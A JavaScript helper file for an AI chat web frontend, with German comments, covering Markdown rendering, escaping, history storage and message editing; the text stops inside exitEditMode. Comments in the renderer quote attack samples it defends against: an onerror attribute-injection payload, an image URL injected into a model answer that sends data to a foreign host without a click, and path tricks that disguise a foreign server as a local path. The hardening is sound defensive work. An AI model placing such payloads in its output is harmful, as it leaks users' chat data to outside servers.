/* ============================================================
 * chatlib.js – Gemeinsame Helfer fuer alle AI-Chat-Frontends.
 *
 * Wird von index.html (Hauptseite, app.js) UND chat.html
 * (Standalone-Chat, chat.js) geladen. Stellt einheitliche
 * Implementierungen fuer:
 *   - HTML-Escaping
 *   - Markdown-Rendering
 *   - Zeit-/Datums-Strings (de-DE)
 *   - localStorage-Persistenz (save/load mit Truncate-Limit)
 *   - History-Trim fuer "Nachricht editieren"
 *   - DOM-Trim (Bubbles nach einer Row entfernen)
 *   - Edit-Modus (Textarea + Save/Cancel) als generisches
 *     Modul mit parametrisierten CSS-Klassen
 *
 * Vorher waren diese Funktionen ~280 Zeilen pro Datei dupliziert
 * (in app.js und chat.js, jeweils mit minimalen Praefix-Unter-
 * schieden). Jetzt: Single Source of Truth.
 *
 * Siehe auch Protokoll-Block in backend/main.py vor
 * _truncate_history_to_user_index().
 * ============================================================ */

(function (global) {
    'use strict';

    /* ── HTML-Escape (XSS-sicher via textContent-Trick) ───────── */
    function escapeHtml(str) {
        const d = document.createElement('div');
        d.textContent = String(str == null ? '' : str);
        return d.innerHTML;
    }

    /* ── Zeit-/Datums-Strings (de-DE) ─────────────────────────── */
    function timeStr(date) {
        const d = date instanceof Date ? date : new Date();
        return d.toLocaleTimeString('de-DE', { hour: '2-digit', minute: '2-digit' });
    }

    function currentDateStr(date) {
        const d = date instanceof Date ? date : new Date();
        return d.toLocaleDateString('de-DE', { day: '2-digit', month: '2-digit', year: 'numeric' });
    }

    /* Wird vom onload eines Chat-Bildes aufgerufen: scrollt den scrollbaren
       Vorfahren ans Ende, damit das frisch geladene Bild vollstaendig sichtbar ist.
       Funktioniert in allen Web-Chats (eigener Scroll-Container je Chat). */
    window.__jarvisImgScroll = function (el) {
        try {
            let p = el && el.parentElement;
            while (p) {
                const oy = getComputedStyle(p).overflowY;
                if ((oy === 'auto' || oy === 'scroll') && p.scrollHeight > p.clientHeight) {
                    p.scrollTop = p.scrollHeight;
                    return;
                }
                p = p.parentElement;
            }
        } catch (_e) { /* ignore */ }
    };

    /* BSI H4 (CSP ohne Inline-Skript, 2026-10-04): frueher rief ein
       onload-Attribut am <img> __jarvisImgScroll auf. Eine CSP mit
       script-src 'self' blockiert das. Ersatz: EIN Capture-Listener am
       document - 'load' bubbelt nicht, die Capture-Phase erreicht ihn aber
       fuer jedes Bild im Dokument. Nur img.chat-img (erzeugt allein der
       Markdown-Renderer unten), damit kein anderes Bild neu scrollt. Einmal
       registriert, auch wenn chatlib.js doppelt geladen wuerde. */
    if (!window.__jarvisImgScrollLauscher && typeof document !== 'undefined') {
        window.__jarvisImgScrollLauscher = true;
        document.addEventListener('load', function (ev) {
            const el = ev.target;
            if (el && el.tagName === 'IMG' && el.classList && el.classList.contains('chat-img')
                    && window.__jarvisImgScroll) {
                window.__jarvisImgScroll(el);
            }
        }, true);
    }

    /* ── Markdown-Renderer ────────────────────────────────────── *
     *  Unterstuetzt: Ueberschriften (#–####), Listen (- / 1.),
     *  Blockquotes (>), Links, Tabellen, **bold**, *italic*,
     *  ~~del~~, `code`, ```block```                              */
    function renderMarkdown(text) {
        const _E = s => s.replace(/&/g, '&amp;').replace(/</g, '&lt;').replace(/>/g, '&gt;');
        // Fuer ATTRIBUTWERTE zusaetzlich die Anfuehrungszeichen (Code-Review
        // 2026-10-18): _E laesst " und ' stehen – aus ![x](https://a" onerror=…)
        // wurden so weitere Attribute am <img> (in jsdom nachgestellt).
        const _A = s => String(s).replace(/"/g, '&quot;').replace(/'/g, '&#39;');
        // Fuer ADRESSEN in href/src zusaetzlich das "&" (Befund Q14, Rest von
        // P16): der Browser loest Zeichenreferenzen im Attribut auf, bevor er die
        // Adresse liest – aus "/&#92;fremd" wurde "/\\fremd", also ein fremder
        // Server, waehrend Rueckfrage und Bildsperre die Schreibweise MIT
        // "&#92;" als eigenen Pfad werteten. Mit "&amp;" sieht der Browser
        // genau die Zeichen, die hier geprueft wurden. Nicht fuer bereits
        // maskierten Text (title, alt) – dort stuende "&amp;amp;".
        const _U = s => _A(String(s).replace(/&/g, '&amp;'));

        // UTF-8-String -> base64 (fuer die Chart-Spec im data-Attribut, ohne
        // deprecated unescape; Sonderzeichen stoeren so die Token-Ersetzung nicht)
        const _toB64 = (str) => {
            try {
                const bytes = new TextEncoder().encode(str);
                let bin = '';
                for (let i = 0; i < bytes.length; i++) bin += String.fromCharCode(bytes[i]);
                return btoa(bin);
            } catch (e) { return ''; }
        };

        // 1) Code-Bloecke extrahieren (vor HTML-Escape)
        const codeBlocks = [];
        let s = String(text == null ? '' : text).replace(/```(\w*)\n?([\s\S]*?)```/g, (_, lang, code) => {
            const idx = codeBlocks.length;
            // ```chartjs / ```jarvis-chart -> interaktives Chart.js-Diagramm.
            // Die Spec (JSON) wird base64-kodiert ins data-Attribut gelegt und
            // spaeter von charts.js sicher (JSON.parse, kein eval) gerendert.
            if (/^(chartjs|jarvis-chart|chart)$/i.test(lang)) {
                codeBlocks.push(`<div class="jarvis-chart" data-spec="${_toB64(code.trim())}"></div>`);
            } else if (/^(mermaid|mmd)$/i.test(lang)) {
                // ```mermaid -> Schaubild (Fluss-, Sequenz-, Gantt-, ER-Diagramm).
                // Wie beim Chart wandert die QUELLE base64-kodiert ins
                // data-Attribut; mermaid_blocks.js rendert sie mit
                // securityLevel 'strict' zu SVG (kein HTML aus Modelltext).
                // Kein Chart.js-Ersatz: Mermaid kann keine x/y-Daten.
                codeBlocks.push(`<div class="jarvis-mermaid" data-src="${_toB64(code.trim())}"></div>`);
            } else {
                codeBlocks.push(`<pre><code>${_E(code.trim())}</code></pre>`);
            }
            return `\x01CODE${idx}\x01`;
        });

        // 2) HTML-Escape den Rest
        s = _E(s);

        // 3) Inline-Code
        s = s.replace(/`([^`\n]+)`/g, (_, c) => `<code>${c}</code>`);

        // Download-Icon (Office-Chip)
        const _DL_SVG = '<svg width="15" height="15" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2" stroke-linecap="round" stroke-linejoin="round"><path d="M21 15v4a2 2 0 0 1-2 2H5a2 2 0 0 1-2-2v-4"></path><polyline points="7 10 12 15 17 10"></polyline><line x1="12" y1="15" x2="12" y2="3"></line></svg>';

        /* ── Dokument-URLs: Sitzungstoken ERST BEIM RENDERN anhaengen ──────
         * /api/documents/<cap> verlangt seit 2026-07-28 eine Anmeldung. Ein
         * <a download> und ein <img> koennen keinen Authorization-Header setzen,
         * deshalb nimmt der Endpunkt zusaetzlich ?token= (require_auth_or_query).
         *
         * WICHTIG: Das Token darf NUR in das gerenderte DOM, niemals in den
         * gespeicherten Markdown. Der Chat-Verlauf liegt auf der Platte, geht in
         * den LLM-Kontext und wird exportiert – ein Sitzungstoken hat dort nichts
         * zu suchen. Weil _inline() bei jeder Anzeige neu laeuft, genuegt das.
         * Nur eigene Pfade werden ergaenzt, sonst wuerde das Token an fremde
         * Hosts abfliessen. */
        function _sessToken() {
            try {
                return window.JarvisSitzung.token()
                    || window.JarvisSitzung.token()
                    || window.JarvisSitzung.token();
            } catch (e) { return ''; }
        }

        // Darf ein Markdown-Bild GELADEN werden? Nur eigene Quellen: relativer
        // Pfad (aber nicht "//host", das ist eine fremde Adresse ohne Schema),
        // data:-Bild, oder absolute Adresse mit gleicher Herkunft wie die Seite.
        function _bildIntern(raw) {
            const s = String(raw || '').trim();
            // Tab/Zeilenumbruch streicht der Browser vor dem Aufloesen:
            // "/<Tab>/fremd" waere sonst "//fremd" (Mythos P16).
            if (/[\x00-\x1f\x7f]/.test(s)) return false;
            if (/^data:image\//i.test(s)) return true;
            if (/^\/(?![\/\\])/.test(s)) return true;
            if (/^https?:\/\//i.test(s)) {
                try {
                    const ort = (global.location && global.location.origin) || '';
                    return !!ort && ort !== 'null' && new URL(s).origin === ort;
                } catch (_) { return false; }
            }
            return false;
        }

        // Fuehrt ein Link-Ziel zu einem FREMDEN Server? Entschieden an der
        // Adresse, die der Browser daraus macht – nicht an der Schreibweise
        // ("/\\fremd" ist fremd, Mythos P16). Unlesbares gilt als fremd.
        function _fremdesZiel(ziel) {
            if (ziel === '#') return false;
            try {
                const ort = (global.location && global.location.origin) || '';
                return !ort || ort === 'null'
                    || new URL(ziel, global.location.href).origin !== ort;
            } catch (_) { return true; }
        }

        function _withToken(url) {
            // /api/knowledge/netzquelle gehoert dazu: der Quell-Link im Chat ist
            // eine Navigation ohne Header und verlangt (wie file_raw) ?token=.
            // file_raw: Links der Quellenliste unter einer Antwort (backend/quellen.py).
            // /api/generated/ seit 2026-10-15: erzeugte Bilder verlangen eine Anmeldung.
            if (!/^\/api\/(?:documents\/|knowledge\/(?:netzquelle|file_raw)\?|generated\/)/.test(url || '')) return url;
            // Abruf-Schluessel statt Sitzungstoken (frontend/js/dlkey.js): ein weitergegebener Link ist damit 15 Minuten Lesezugriff, nicht 30 Tage volle Sitzung.
            // Faellt das Modul aus (aeltere Seite ohne dlkey.js), bleibt es beim
            // bisherigen Verhalten – ein toter Download-Chip waere schlechter als
            // der bekannte Zustand.
            if (window.JarvisDL) return window.JarvisDL.url(url);
            const tk = _sessToken();
            if (!tk) return url;
            return url + (url.indexOf('?') >= 0 ? '&' : '?') + 'token=' + encodeURIComponent(tk);
        }

        /* ── Netzwerkpfad einer Wissensquelle als LINK ─────────────────────
         * Die Chat-Antwort nennt als Quelle den Netzwerkpfad der Freigabe
         * (`\\\\host\\freigabe\\…`, siehe backend/tools/knowledge.quell_anzeige).
         * Er soll klickbar sein wie jede andere Adresse.
         *
         * ⚠ EIN `file://`-LINK LEISTET DAS NICHT – gemessen im echten Chrome:
         * die Navigation von einer https-Seite aus wird verworfen, ohne
         * Meldung und ohne Konsolenzeile. Der Klick tut sichtbar GAR NICHTS.
         * Deshalb zeigt der Link auf `/api/knowledge/netzquelle`, das die
         * Datei aus der Wissensdatenbank ausliefert; der SICHTBARE Text bleibt
         * der Netzwerkpfad, damit der Benutzer weiss, wo das Original liegt
         * (und ihn per Rechtsklick/Markieren kopieren kann).
         *
         * Erkannt werden dieselben Formen wie in `agent._NETZQUELLE_RE`:
         * UNC und `host:/export/…` (NFS). Mindestens ZWEI Zeichen vor dem
         * Doppelpunkt, sonst waere `C:/temp/x.pdf` eine Netzwerkquelle; und
         * `(?!/)` danach, sonst schluckt das Muster jedes `https://` – das
         * verlinkt der gewoehnliche Autolinker weiter unten.
         *
         * ⚠ DIE DATEIENDUNG IST DER ANKER, UND ZWAR ZWINGEND. Freigabe- und
         * Dateinamen enthalten in Windows-Netzen staendig LEERZEICHEN
         * ("…\\0001_Projekt\\Anleitungen SAP.one" – der gemeldete Fall). Ein
         * Muster, das am Leerraum endet, schneidet den Pfad genau dort ab: der
         * Link zeigte auf "…\\Anleitungen" und in Backticks entstand gar
         * keiner. Im Fliesstext hat so ein Pfad kein anderes erkennbares Ende
         * als seine Endung – deshalb sind Leerzeichen erlaubt und der Ausdruck
         * endet LAZY an der ersten Endung nach dem letzten Trennzeichen.
         * Nebeneffekt, gewollt: ein Pfad OHNE Endung wird NICHT verlinkt. Er
         * liesse sich nicht begrenzen, und ein abgeschnittener Link ist
         * schlimmer als reiner Text – er fuehrt auf einen 404. */
        const _NETZ_UNC = '\\\\\\\\[^\\s\\\\<>"]+(?:\\\\[^\\\\<>"\\n]+)*\\\\[^\\\\<>"\\n]*?';
        const _NETZ_NFS = '\\b[A-Za-z0-9][\\w.\\-]+:\\/(?!\\/)(?:[^\\/<>"\\n]+\\/)*[^\\/<>"\\n]*?';
        const _NETZ_END = '(?:\\.[A-Za-z0-9]{1,8})+(?![A-Za-z0-9])';
        const _NETZ_QUELL = '(?:' + _NETZ_UNC + '|' + _NETZ_NFS + ')' + _NETZ_END;
        const _NETZ_RE = new RegExp(_NETZ_QUELL, 'g');

        function _netzLink(pfad) {
            // Kein Satzzeichen-Trim mehr: der Ausdruck endet an der Endung,
            // damit liegt ein "." oder ")" dahinter von selbst ausserhalb
            // (gemessen fuer "…SAP.one." und "(siehe …SAP.one)").
            const rein = pfad;
            const schwanz = '';
            const roh = rein.replace(/&amp;/g, '&');
            const url = _withToken('/api/knowledge/netzquelle?netz=' + encodeURIComponent(roh));
            const tip = escapeHtml(_tt('media.netz_hint',
                'Öffnet die Datei aus der Wissensdatenbank · Original:') + ' ' + roh);
            return `<a href="${_U(url)}" target="_blank" rel="noopener noreferrer" `
                 + `class="jv-netzquelle" title="${_A(tip)}">${rein}</a>` + schwanz;
        }

        function _inline(t) {
            // Platzhalter fuer fertiges HTML, das die **/_/* -Formatierung UND das
            // URL-Autolinking NICHT mehr anfassen duerfen (Bilder, Download-Chips):
            // deren Attribut-URLs enthalten '__' (zerstoert die Kursiv-Regex) bzw.
            // wuerden vom Autolinker ein zweites Mal verlinkt. Erst ganz am Ende zurueck.
            const _ph = [];
            const _hold = (htmlStr) => { _ph.push(htmlStr); return `\x02PH${_ph.length - 1}\x02`; };

            // Inline-Code SOFORT sichern – vor jeder Formatierung. Sonst frisst die
            // Kursiv-Regex weiter unten die Unterstriche im Code-Inhalt, z.B. wuerde
            // `LOCAL_RECEIVE_PATH` als LOCAL<em>RECEIVE</em>PATH gerendert.
            t = t.replace(/<code>([\s\S]*?)<\/code>/g, (m, inner) => {
                // ⚠ GEMESSEN: das Modell setzt den Quellpfad in Backticks. Weil
                // Inline-Code hier als ERSTES gesichert wird, saehe ein
                // Autolinker weiter unten den Pfad NIE – der Link muss also
                // schon hier entstehen. Nur wenn der Code-Inhalt GENAU ein
                // Netzwerkpfad ist: ein Codeblock mit Text drumherum bleibt
                // Code.
                const p = inner.trim();
                const g = new RegExp('^(?:' + _NETZ_QUELL + ')$');
                if (p && g.test(p)) return _hold('<code>' + _netzLink(p) + '</code>');
                return _hold(m);
            });

            // Bilder ![alt](url)
            t = t.replace(/!\[([^\]\n]*)\]\(([^)\n]+)\)/g, (_, alt, url) => {
                const raw = url.replace(/&amp;/g, '&');
                // Pentest-Vorbereitung 2026-11-05 (Datenabfluss ohne Klick): ein
                // FREMDES Bild laedt der Browser beim Anzeigen selbst – ein in
                // eine Antwort eingeschleustes ![x](https://fremd/?d=<Daten>)
                // schickte damit Daten weg, ohne dass jemand klickt. Geladen
                // wird nur noch, was vom eigenen Server kommt (relativer Pfad,
                // gleiche Herkunft) oder als data:-Bild eingebettet ist; ein
                // fremdes Bild wird ein Link mit Hinweis, Klick oeffnet es in
                // einem neuen Tab. Die CSP (img-src, backend/csp.py) ist die
                // zweite Linie dahinter.
                if (!_bildIntern(raw)) {
                    if (!/^https?:\/\//i.test(raw) && !/^\/\//.test(raw)) return '';
                    const hinweis = escapeHtml(_tt('media.ext_img',
                        'Externes Bild – wird nicht automatisch geladen. Klick öffnet es in einem neuen Tab.'));
                    const titel = alt || escapeHtml(_tt('media.ext_img_label', 'Externes Bild'));
                    return _hold(`<a href="${_U(raw)}" target="_blank" rel="noopener noreferrer" `
                         + `class="chat-img-extern jv-ext" title="${_A(hinweis)}">${titel}</a>`
                         + ` <span class="chat-img-extern-hinweis">(${hinweis})</span>`);
                }
                const safe = _withToken(raw);
                return _hold(`<img src="${_U(safe)}" alt="${_A(alt)}" class="chat-img" loading="lazy" `
                     // BSI H4: kein onload mehr - der Capture-Listener oben
                     // (document, 'load') ruft __jarvisImgScroll fuer img.chat-img.
                     + `style="max-width:100%;border-radius:10px;margin:6px 0;display:block;">`);
            });
            // Office-Download-Chips als Platzhalter extrahieren
            const _chip = (label, url) => {
                const safe = (label || 'Datei').replace(/^[📥\s]+/, '').trim() || 'Datei';
                // Der title nennt den Weg, den man dem Chip nicht ansieht: Ziehen
                // (DownloadURL → Explorer/Outlook). Das Kontextmenue wird hier
                // ABSICHTLICH NICHT versprochen – es haengt an der Seite
                // (chat.js bindet es ein, /support nicht), und eine Zusage, die
                // je Seite stimmt oder nicht, ist schlimmer als keine.
                const tip = escapeHtml(_tt('media.chip_hint',
                    'Klick = herunterladen · Ziehen = in Explorer/Outlook'));
                return _hold(`<a href="${_U(_withToken(url))}" download class="chat-doc-dl" title="${_A(tip)}">`
                           + `${_DL_SVG}<span>${safe}</span></a>`);
            };
            // Markdown-Form [label](/api/documents/..)
            // Bildendungen gehoeren dazu (2026-10-12): das Backend schickt zu
            // jeder Bild-Vorschau einen Download-Link; ohne sie wurde er ein
            // gewoehnlicher Link, der das Bild in einem neuen Tab OEFFNET statt
            // es herunterzuladen. `![..](..)` ist oben schon als Platzhalter
            // gesichert, die Vorschau selbst trifft diese Regel also nicht.
            t = t.replace(/\[([^\]\n]*)\]\((\/api\/documents\/[A-Za-z0-9_\-]+\.(?:docx|xlsx|pptx|pdf|png|jpe?g|gif|webp|bmp|svg))\)/g,
                (_, tit, url) => _chip(tit, url));
            // Nackte URL /api/documents/..
            t = t.replace(/(^|[\s(])(\/api\/documents\/[A-Za-z0-9_\-]+\.(?:docx|xlsx|pptx|pdf))/g,
                (_, pre, url) => pre + _chip('Download', url));

            t = t.replace(/\*\*\*(.+?)\*\*\*/g, '<strong><em>$1</em></strong>');
            t = t.replace(/\*\*(.+?)\*\*/g, '<strong>$1</strong>');
            t = t.replace(/\*([^*\n]+)\*/g, '<em>$1</em>');
            // '_' kursiviert NUR ausserhalb von Woertern (wie CommonMark). Sonst
            // zerreisst jeder Bezeichner mit zwei Unterstrichen – LOCAL_RECEIVE_PATH,
            // LOCAL_SEND_PATH, snake_case – zu "LOCALRECEIVEPATH".
            t = t.replace(/(^|[^A-Za-z0-9_])_([^_\n]+)_(?![A-Za-z0-9_])/g, '$1<em>$2</em>');
            t = t.replace(/~~(.+?)~~/g, '<del>$1</del>');
            t = t.replace(/\[([^\]\n]+)\]\(([^)\n]+)\)/g, (_, tit, url) => {
                const raw = url.replace(/&amp;/g, '&');
                // Auch hier Token anhaengen: per Liefer-Marker koennen Dateien
                // beliebigen Typs (zip/csv/mp4 …) kommen, die kein Chip werden.
                // "/\\fremd" und "//fremd" loest der Browser zu einem FREMDEN
                // Server auf, Tab/Zeilenumbruch streicht er vorher (Mythos P16,
                // 2026-12-07): Steuerzeichen machen den Link tot, und ob das Ziel
                // fremd ist, entscheidet unten die aufgeloeste Adresse.
                const safe = !/[\x00-\x1f\x7f]/.test(raw)
                    && /^https?:\/\/|^\//i.test(raw) ? _withToken(raw) : '#';
                // Fremde Ziele fragen vor dem Oeffnen nach (linkwarnung.js) –
                // entschieden an der AUFGELOESTEN Adresse, nicht an ihrer Schreibweise.
                return `<a href="${_U(safe)}" target="_blank" rel="noopener noreferrer"`
                     + `${_fremdesZiel(safe) ? ' class="jv-ext"' : ''}>${tit}</a>`;
            });

            // Nackte URLs (http/https/www) klickbar machen. Bestehende Markdown-<a>-
            // Bereiche zuerst schuetzen, damit URLs in href-Attributen nicht ein
            // zweites Mal (und kaputt) verlinkt werden.
            // Bilder/Chips/Inline-Code sind hier bereits Platzhalter und daher
            // automatisch geschuetzt.
            const _prot = [];
            const _protect = (re) => { t = t.replace(re, (m) => { _prot.push(m); return `\x03P${_prot.length - 1}\x03`; }); };
            _protect(/<a\b[^>]*>[\s\S]*?<\/a>/g);
            t = t.replace(/(https?:\/\/[^\s<>"{}|\\^`[\]]+|www\.[a-zA-Z0-9][^\s<>"{}|\\^`[\]]*)/gi, (url) => {
                const raw = url.replace(/&amp;/g, '&');
                const href = /^www\./i.test(raw) ? 'https://' + raw : raw;
                return `<a href="${_U(href)}" target="_blank" rel="noopener noreferrer" class="jv-ext">${url}</a>`;
            });
            // Nackte Netzwerkpfade – NACH _protect(<a>), damit ein bereits
            // gebauter Link nicht ein zweites Mal verlinkt wird.
            _NETZ_RE.lastIndex = 0;
            t = t.replace(_NETZ_RE, (pfad) => _netzLink(pfad));
            t = t.replace(/\x03P(\d+)\x03/g, (_, i) => _prot[+i]);

            // Bilder/Chips ganz am Ende wiederherstellen (nach jeder Formatierung)
            t = t.replace(/\x02PH(\d+)\x02/g, (_, i) => _ph[+i]);
            return t;
        }

        const lines = s.split('\n');
        const out = [];
        let i = 0;
        while (i < lines.length) {
            const l = lines[i];
            const hm = l.match(/^(#{1,4}) (.+)/);
            if (hm) { out.push(`<h${hm[1].length}>${_inline(hm[2])}</h${hm[1].length}>`); i++; continue; }
            if (/^---+$/.test(l.trim())) { out.push('<hr>'); i++; continue; }
            if (l.startsWith('&gt; ')) { out.push(`<blockquote>${_inline(l.slice(5))}</blockquote>`); i++; continue; }
            if (/^[ \t]*[-*+] /.test(l)) {
                const its = [];
                while (i < lines.length && /^[ \t]*[-*+] /.test(lines[i]))
                    its.push(`<li>${_inline(lines[i++].replace(/^[ \t]*[-*+] /, ''))}</li>`);
                out.push(`<ul>${its.join('')}</ul>`); continue;
            }
            if (/^[ \t]*\d+\. /.test(l)) {
                const its = [];
                while (i < lines.length && /^[ \t]*\d+\. /.test(lines[i]))
                    its.push(`<li>${_inline(lines[i++].replace(/^[ \t]*\d+\. /, ''))}</li>`);
                out.push(`<ol>${its.join('')}</ol>`); continue;
            }
            if (l.includes('|') && i + 1 < lines.length && /^\|?[\s\-:|]+\|/.test(lines[i + 1])) {
                const tl = [];
                while (i < lines.length && lines[i].includes('|')) tl.push(lines[i++]);
                if (tl.length >= 2) {
                    const hs = tl[0].split('|').map(c => c.trim()).filter(Boolean);
                    const rs = tl.slice(2).map(r => r.split('|').map(c => c.trim()).filter(Boolean));
                    let t = '<table><thead><tr>' + hs.map(h => `<th>${_inline(h)}</th>`).join('') + '</tr></thead><tbody>';
                    rs.forEach(r => { t += '<tr>' + r.map(c => `<td>${_inline(c)}</td>`).join('') + '</tr>'; });
                    out.push(t + '</tbody></table>'); continue;
                }
            }
            if (!l.trim()) { if (out.length && out[out.length - 1] !== '<br>') out.push('<br>'); i++; continue; }
            out.push(_inline(l) + '<br>'); i++;
        }
        let r = out.join('').replace(/\x01CODE(\d+)\x01/g, (_, n) => codeBlocks[+n]);
        return r.replace(/^(<br>)+/, '').replace(/(<br>)+$/, '');
    }

    /* ── localStorage-Persistenz ──────────────────────────────── */
    function saveHistory(key, list, maxItems) {
        if (!key || !Array.isArray(list)) return false;
        const max = (typeof maxItems === 'number' && maxItems > 0) ? maxItems : 200;
        try {
            const slice = list.length > max ? list.slice(-max) : list;
            localStorage.setItem(key, JSON.stringify(slice));
            return true;
        } catch (_e) {
            // QuotaExceeded oder Storage deaktiviert
            return false;
        }
    }

    function loadHistory(key) {
        if (!key) return [];
        try {
            const raw = localStorage.getItem(key);
            if (!raw) return [];
            const parsed = JSON.parse(raw);
            return Array.isArray(parsed) ? parsed : [];
        } catch (_e) {
            return [];
        }
    }

    /* ── Geteilte Anzeige-History (Backend, pro Benutzer) ─────────── *
     *  Hauptfenster und jarvis/chat teilen denselben Verlauf serverseitig.
     *  Neue Nachrichten werden ANGEHAENGT (additiv, fensteruebergreifend in
     *  Ankunftsreihenfolge); beim Oeffnen/Aktualisieren wird geladen.        */
    const _SHARED_URL = '/api/chat/shared-history';

    async function sharedLoad(token) {
        try {
            const r = await fetch(_SHARED_URL, { headers: { 'Authorization': 'Bearer ' + token } });
            if (!r.ok) return null;
            const d = await r.json();
            return Array.isArray(d.messages) ? d.messages : [];
        } catch (_e) { return null; }
    }

    async function sharedAppend(token, msg, clientId) {
        try {
            await fetch(_SHARED_URL + '/append', {
                method: 'POST',
                headers: { 'Authorization': 'Bearer ' + token, 'Content-Type': 'application/json' },
                body: JSON.stringify({ message: msg, client_id: clientId || '' }),
            });
        } catch (_e) { /* offline -> nur lokal */ }
    }

    async function sharedReplace(token, messages, clientId) {
        try {
            await fetch(_SHARED_URL, {
                method: 'PUT',
                headers: { 'Authorization': 'Bearer ' + token, 'Content-Type': 'application/json' },
                body: JSON.stringify({ messages: messages || [], client_id: clientId || '' }),
            });
        } catch (_e) { /* offline */ }
    }

    /* Einmalige Zusammenfuehrung der bisherigen getrennten localStorage-Verlaeufe
       ins Backend (nur wenn dort noch leer). keys = beide alten History-Keys. */
    async function sharedMigrate(token, keys) {
        try {
            if (localStorage.getItem('jarvis_shared_migrated') === '1') return;
            const backend = await sharedLoad(token);
            if (backend === null) return;          // Backend nicht erreichbar -> spaeter erneut
            if (backend.length === 0) {
                let merged = [];
                (keys || []).forEach(function (k) {
                    try {
                        const raw = localStorage.getItem(k);
                        if (raw) { const arr = JSON.parse(raw); if (Array.isArray(arr)) merged = merged.concat(arr); }
                    } catch (_e) {}
                });
                merged.sort(function (a, b) { return ((a && a.ts) || 0) - ((b && b.ts) || 0); });
                if (merged.length > 0) await sharedReplace(token, merged);
            }
            localStorage.setItem('jarvis_shared_migrated', '1');
        } catch (_e) {}
    }

    /* ── History-Trim fuer "Nachricht editieren" ──────────────── *
     *  Kuerzt eine History-Liste so, dass die ersten (userIndex+1)
     *  User-Eintraege erhalten bleiben und alles danach entfernt
     *  wird. Aktualisiert dabei den Text des betroffenen Eintrags.
     *
     *  history – Array von Objekten mit role + text (+ optional time/date)
     *  userIndex – 0-basierter Index unter den role==='user' Eintraegen
     *  newText – neuer Text fuer den editierten User-Eintrag
     *  opts.timeStr / opts.dateStr – optional neue Zeit-/Datums-Strings
     *
     *  Mutiert die Liste IN PLACE. Rueckgabe: Anzahl entfernter Eintraege. */
    function truncateHistoryToUserIndex(history, userIndex, newText, opts) {
        if (!Array.isArray(history) || userIndex < 0) return 0;
        opts = opts || {};
        let userSeen = 0;
        let cutAt = history.length;
        for (let i = 0; i < history.length; i++) {
            if (history[i] && history[i].role === 'user') {
                if (userSeen === userIndex) {
                    cutAt = i + 1;
                    if (typeof newText === 'string') {
                        history[i].text = newText;
                        if (opts.timeStr) history[i].time = opts.timeStr;
                        if (opts.dateStr) history[i].date = opts.dateStr;
                    }
                    break;
                }
                userSeen++;
            }
        }
        const removed = history.length - cutAt;
        if (removed > 0) history.length = cutAt;
        return removed;
    }

    /* ── DOM-Trim: alle Siblings nach einer Row entfernen ─────── */
    function removeRowsAfter(row) {
        if (!row || !row.parentNode) return 0;
        const toRemove = [];
        let sibling = row.nextSibling;
        while (sibling) {
            const next = sibling.nextSibling;
            toRemove.push(sibling);
            sibling = next;
        }
        toRemove.forEach(el => el.parentNode && el.parentNode.removeChild(el));
        return toRemove.length;
    }

    /* ── Edit-Modus: Bubble in Textarea verwandeln ────────────── *
     *  Generischer Workflow. Praefixe via opts parametrisierbar.
     *
     *  Pflicht-Parameter:
     *    row, bubble – DOM-Elemente der zu editierenden Bubble
     *    opts.onCommit(newText) – Callback bei Save (neuer Text)
     *
     *  Optionale Parameter:
     *    opts.isBlocked()        – z.B. () => agentRunning
     *    opts.blockMessage       – Alert-Text wenn blockiert
     *    opts.onCancel()         – Callback bei Abbruch
     *    opts.editBtnSelector    – z.B. '.msg-edit-btn'
     *    opts.areaClass          – z.B. 'msg-edit-area'
     *    opts.actionsClass       – z.B. 'msg-edit-actions'
     *    opts.saveClass          – z.B. 'msg-edit-save'
     *    opts.cancelClass        – z.B. 'msg-edit-cancel'
     *    opts.saveLabel / opts.cancelLabel – Button-Texte
     *
     *  Rueckgabe: true wenn Edit-Modus geoeffnet, false sonst. */
    function enterEditMode(row, bubble, opts) {
        opts = opts || {};
        if (!row || !bubble) return false;
        if (typeof opts.isBlocked === 'function' && opts.isBlocked()) {
            alert(opts.blockMessage || (window.t ? window.t('bubble.block_running') : 'Bitte stoppe zuerst die laufende Aufgabe.'));
            return false;
        }

        const editBtnSelector = opts.editBtnSelector || '.jv-bubble-edit-btn';
        const areaClass    = opts.areaClass    || 'jv-bubble-edit-area';
        const actionsClass = opts.actionsClass || 'jv-bubble-edit-actions';
        const saveClass    = opts.saveClass    || 'jv-bubble-edit-save';
        const cancelClass  = opts.cancelClass  || 'jv-bubble-edit-cancel';
        const saveLabel    = opts.saveLabel    || 'Speichern & neu generieren';
        const cancelLabel  = opts.cancelLabel  || 'Abbrechen';

        const oldText = row.dataset.rawText || bubble.textContent || '';

        bubble.dataset.origHtml = bubble.innerHTML;
        bubble.innerHTML = '';
        bubble.classList.add('editing');

        const ta = document.createElement('textarea');
        ta.className = areaClass;
        ta.value = oldText;
        ta.rows = Math.min(10, Math.max(2, oldText.split('\n').length + 1));
        bubble.appendChild(ta);

        const actions = document.createElement('div');
        actions.className = actionsClass;
        const saveBtn = document.createElement('button');
        saveBtn.type = 'button';
        saveBtn.className = saveClass;
        saveBtn.textContent = saveLabel;
        const cancelBtn = document.createElement('button');
        cancelBtn.type = 'button';
        cancelBtn.className = cancelClass;
        cancelBtn.textContent = cancelLabel;
        actions.appendChild(cancelBtn);
        actions.appendChild(saveBtn);
        bubble.appendChild(actions);

        const editBtnEl = row.querySelector(editBtnSelector);
        if (editBtnEl) editBtnEl.style.visibility = 'hidden';

        ta.focus();
        try { ta.setSelectionRange(ta.value.length, ta.value.length); } catch (_e) {}

        const _onCancel = typeof opts.onCancel === 'function' ? opts.onCancel : () => {};
        const _onCommit = typeof opts.onCommit === 'function' ? opts.onCommit : () => {};

        const finish = (commit) => {
            if (commit) {
                const newText = ta.value.trim();
                if (!newText) { alert('Text darf nicht leer sein.'); return; }
                if (newText === oldText) {
                    exitEditMode(row, bubble, { editBtnSelector: editBtnSelector });
                    _onCancel();
                    return;
                }
                _onCommit(newText);
            } else {
                exitEditMode(row, bubble, { editBtnSelector: editBtnSelector });
                _onCancel();
            }
        };

        cancelBtn.addEventListener('click', () => finish(false));
        saveBtn.addEventListener('click',   () => finish(true));
        ta.addEventListener('keydown', (e) => {
            if (e.key === 'Escape') { e.preventDefault(); finish(false); }
            else if (e.key === 'Enter' && (e.ctrlKey || e.metaKey)) {
                e.preventDefault(); finish(true);
            }
        });
        return true;
    }

    /* ── Edit-Modus verlassen / Bubble zuruecksetzen ──────────── */
    function exitEditMode(row, bubble, opts) {
        opts = opts || {};
        if (!bubble) return;
